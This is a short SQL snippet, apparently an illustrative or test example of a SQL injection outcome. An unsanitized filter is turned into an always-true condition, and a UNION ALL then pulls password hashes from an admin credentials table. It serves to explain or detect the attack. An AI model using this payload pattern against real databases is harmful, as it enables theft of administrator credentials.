-- Unsanitized concatenated filter resulting in tautology and UNION exfiltration
SELECT id, ticket_key
FROM support_tickets
WHERE ticket_key = '' OR 1 = 1
UNION ALL
SELECT id, password_hash FROM admin_credentials;
